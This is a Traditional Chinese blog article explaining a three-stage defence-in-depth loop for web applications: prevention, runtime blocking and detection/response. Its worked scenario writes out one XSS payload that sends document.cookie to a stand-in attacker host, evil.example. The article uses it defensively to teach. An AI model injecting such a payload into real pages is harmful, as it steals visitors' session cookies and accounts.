---
title: "縱深防禦（Defence in depth）：預防、即時攔截與偵測回應"
---

**你會學到：** 為什麼單一防線遲早會破功、真正的「正交防禦層」與「重複做同一種檢查」差在哪裡、三階段資安迴圈（預防、即時攔截、偵測回應）如何在實戰中接住一個漏網的 bug，以及怎麼避開讓團隊把防禦關掉的告警疲乏與脆弱規則。

每一道資安防線遲早都會出包。趕上線時工程師用了 `dangerouslySetInnerHTML` 卻忘了 sanitize；某個間接相依的 npm 套件爆出漏洞；承載 rate limit 的 Redis 在高負載下重啟；reverse proxy 升級後漏送了一個 header。

如果整座系統的安全只靠單一道牆——「React 會自動 escape」、「前面有 Cloudflare WAF 擋著」或「middleware 會檢查登入」——只要那一層破了，就會直接演變成資料外洩。**Defence in depth（縱深防禦）** 的前提是假設任何一層*總有一天會失效*，所以在它後面放上獨立運作的下一層，讓單一失誤只停留在可控的 bug，而不會變成新聞頭條。

把整套 web 應用的防線組織起來，最清楚的方法是一個**三階段迴圈**：

![Three-stage defence-in-depth loop](diagram:security-three-stage-loop)

## 第一階段：上線前預防（Shift Left）

預防的目標是在程式碼進正式環境之前，就把整類漏洞消滅掉——這時候修只要幾分鐘，不用半夜做事件回應：

- **架構層面的硬性約束：** 讓不安全的寫法在預設下根本做不到。把 session 憑證鎖在 BFF 後面的 **`HttpOnly` cookie**（瀏覽器 JavaScript 讀不到的 cookie），讓前端永遠碰不到原始 token；在 PostgreSQL 不可變資料表上掛 trigger，直接拒絕 `UPDATE`/`DELETE`；用 outbound-only tunnel 關掉源站所有入站 HTTP port。
- **自動化 CI 關卡：** 強制可重現安裝（`npm ci`）、把 GitHub Actions 鎖死到完整 commit SHA、跑密鑰掃描（`gitleaks`）、**SAST**（靜態應用安全測試，程式碼還沒跑之前就掃出危險寫法）、被動 **DAST**（動態應用安全測試，例如 OWASP ZAP，直接掃描運行中的 HTTP 服務是否漏掉安全 header 或 cookie 旗標），再加上每次 PR 必跑的資安 e2e 測試，驗證租戶隔離（查別人的 ID 回 `404`）、CSRF 拒絕（`403`）與 SSRF 攔截。

第一階段的投資報酬率最高，但它有一個天生的盲點：只能抓到*建置當下已知且存在*的問題。它擋不住上游套件剛爆出的 zero-day，也擋不住全新路由裡沒寫進測試的邏輯漏洞。

## 第二階段：即時攔截（Runtime）

當攻擊者把惡意請求打進正式環境時，預防階段已經結束了。這時候必須靠 runtime 防護在幾毫秒內自動擋掉，而不是叫醒工程師手動處理——每一層都直接對應到[系統設計威脅地圖](/blog/where-attacks-happen)上的特定服務：

- **在 edge：** Cloudflare 受管 **WAF**（Web Application Firewall，網站應用防火牆）規則、DDoS 吸收、針對 `/auth/*` 的 IP rate limit，以及由 edge 注入的 `x-origin-secret` header，讓繞過 CDN 直打源站 IP 的探測立刻失敗。
- **在瀏覽器：** **Strict CSP**（Content Security Policy，SSR 搭配每次請求隨機 `nonce`、SSG 搭配建置期 `sha256` hash），就算 HTML 真的被注入惡意標籤，瀏覽器也會拒絕執行；`SameSite=Lax` cookie 擋掉跨站狀態修改。
- **在 API 與 worker：** 嚴格 schema 驗證（Zod）、`Origin`/`Sec-Fetch-Site` 檢查、綁定租戶的 SQL（`WHERE id = $1 AND tenant_id = $2`）、針對原始 bytes 驗證 webhook 簽章、上傳檔案的 magic bytes 檢查、連線當下驗證解析後 IP 的 `publicFetch`，以及 timeout 與 circuit breaker 防止爆量流量或慢相依拖垮整站。
- **在資料庫與物件儲存：** 最小權限的應用程式 DB role、不可變 trigger，以及讀取內容定址（content-addressed）物件時的 SHA-256 完整性驗證。

### 正交防禦層 vs 重複檢查

不是多加一道檢查就叫縱深防禦。在兩層 Node.js middleware 裡跑同一個網址 regex，面對同一個繞過手法（例如 IPv4-mapped IPv6 位址或 `302` 轉址）會一起失守。真正的縱深防禦，是把**失效模式彼此獨立**的層疊在一起：

| 威脅 | 脆弱的「雙重檢查」（相同失效模式） | 正交防禦層（獨立失效模式） |
| --- | --- | --- |
| **XSS**（瀏覽器執行惡意 JS） | 在 template helper 裡對字串跳脫兩次 | 輸出跳脫（React）＋ Strict CSP（瀏覽器強制執行）＋ `HttpOnly` cookie（縮小爆炸半徑） |
| **SSRF**（誘騙伺服器打內網） | 在 BFF 和 API 各寫一次擋 `"localhost"` 的 regex | Socket 連線當下驗解析後 IP ＋ 雲端主機開 IMDSv2（需先 PUT 取 token 才讀得到憑證）＋ 內網 DB／快取設密碼隔離 |
| **IDOR**（換 ID 偷讀別人資料） | 在 middleware 和 handler 各檢查一次 `session` | AuthN token 驗證 ＋ SQL 強制帶 `WHERE tenant_id = $2` ＋ 跨租戶回 `404` 的 e2e 測試 |

就算其中一層因為框架 bug 或人為疏忽破掉，下一層跑在完全不同的執行邊界（瀏覽器、作業系統／雲端主機，或 PostgreSQL）上，依然能撐住。

## 第三階段：偵測、回應，並把迴圈關起來

默默把攻擊擋掉只算做完一半。你還必須知道*有人試圖攻擊*、*是哪一層擋下來的*，以及萬一某一層真的撐不住時*怎麼復原*：

- **應用程式可觀測性：** 透過結構化 log 與指標告警（例如 Grafana 搭配 Prometheus 與 Loki），監控 `401`/`403`/`404`/`429` 異常尖峰、邊界拒絕（origin secret 或 webhook 簽章失敗），以及 SHA-256 完整性不符。
- **瀏覽器與雲端遙測：** 開啟 CSP 違規回報（`report-to`），避免瀏覽器端擋下的 XSS 嘗試對後端完全隱形；同時保留雲端 audit log（AWS CloudTrail、Cloudflare Security Events）。
- **復原與回饋迴圈：** 定期對加密異地備份做非破壞性還原演練、寫好密鑰輪換 runbook，並在每次事件後做不追究個人的 postmortem，把真實攻擊轉成**兩個永久產出**：一條新的第二階段 runtime 規則，與一個放進第一階段 CI 的回歸測試。

## 實戰推演：一個漏網的 bug 怎麼走完三階段

假設工程師做更新日誌預覽頁時用了 `dangerouslySetInnerHTML`，卻忘了 sanitize 使用者可編輯的標題。攻擊者存進了一段 `<script>fetch("https://evil.example/steal?c="+document.cookie)</script>`。

- **只有單道防線時：** React 預設跳脫被繞過，惡意腳本在每個瀏覽者的分頁裡直接執行，讀走 `localStorage` 裡的 token 並靜悄悄盜走帳號；團隊幾個禮拜後收到客訴才知道出事。
- **有三階段迴圈時：**
  1. **第一階段（預防）：** 理想情況下 SAST 會在 code review 階段把 `dangerouslySetInnerHTML` 攔下來。假設團隊為了趕進度特例放行，讓它溜進正式環境。
  2. **第二階段（即時攔截）：** 在 SSR 頁面上，被注入的 `<script>` 沒有該次請求專屬的隨機 nonce，瀏覽器的 Strict CSP 直接拒絕執行。就算極舊版瀏覽器不理會 CSP，session token 也鎖在 BFF 後面的 `HttpOnly` cookie 裡，`document.cookie` 什麼都偷不到。
  3. **第三階段（偵測回應）：** 瀏覽器送出 CSP violation report，直接指出是哪個路由、哪段腳本被攔截。團隊立刻修掉不安全的渲染、移除特例，並在第一階段補上 Playwright 回歸測試，確保同一個洞永遠不會再上線。

## 權衡：什麼時候「多一層」反而更不安全

盲目堆疊防禦層反而會帶來反效果，實務上最常看到兩種坑：

- **告警疲乏：** 如果第三階段只要有路過掃描器打 `/wp-login.php` 就發通知，工程師很快就會把頻道靜音——一個月後真的發生 `asset_corrupt` 或 `origin_refused` 反而沒人看見。告警應該只綁在*需要採取行動的異常*（持續尖峰、真實路由的邊界違規、完整性錯誤），而不是背景網路雜訊。
- **過於脆弱的 runtime 規則：** 太激進的 WAF 規則一誤殺正常客戶，團隊就會被迫切回「僅記錄」或直接關掉；每次加第三方工具就報錯的 CSP，最後會逼得某個人加上 `'unsafe-inline'`，默默把整份政策掏空。

針對每一個高 blast radius 的威脅，挑 **2 到 3 層彼此正交、低維護成本的防線**，並用 CI 自動化驗證它們一直開著，遠比堆十層吵雜的規則可靠得多。

## 本系列文章與三階段的對應

| 章節 | 主題 | 對應核心階段 |
| --- | --- | --- |
| Part 2 | 瀏覽器與前端（XSS、CSP、Nonce vs Hash、BFF、CSRF） | 預防 ＋ 即時攔截 |
| Part 3 | 身分、存取與 API（IDOR、OAuth 2.1、Rate limit、Webhook） | 預防 ＋ 即時攔截 |
| Part 4 | 後端、資料與邊緣層（SSRF、檔案上傳、DB trigger、Tunnel） | 預防 ＋ 即時攔截 |
| Part 5 | 密鑰管理、供應鏈、CI 測試、可觀測性、事件回應與五大攻擊實戰推演 | 預防 ＋ 偵測回應 |

> [!PRINCIPLE] 核心原則
> 資安不是單一道高牆，也不是一堆吵雜的檢查表。在預防、即時攔截與偵測回應之間配對兩到三層彼此獨立的防線，並把每一次真實事件都轉成永久的 CI 測試。
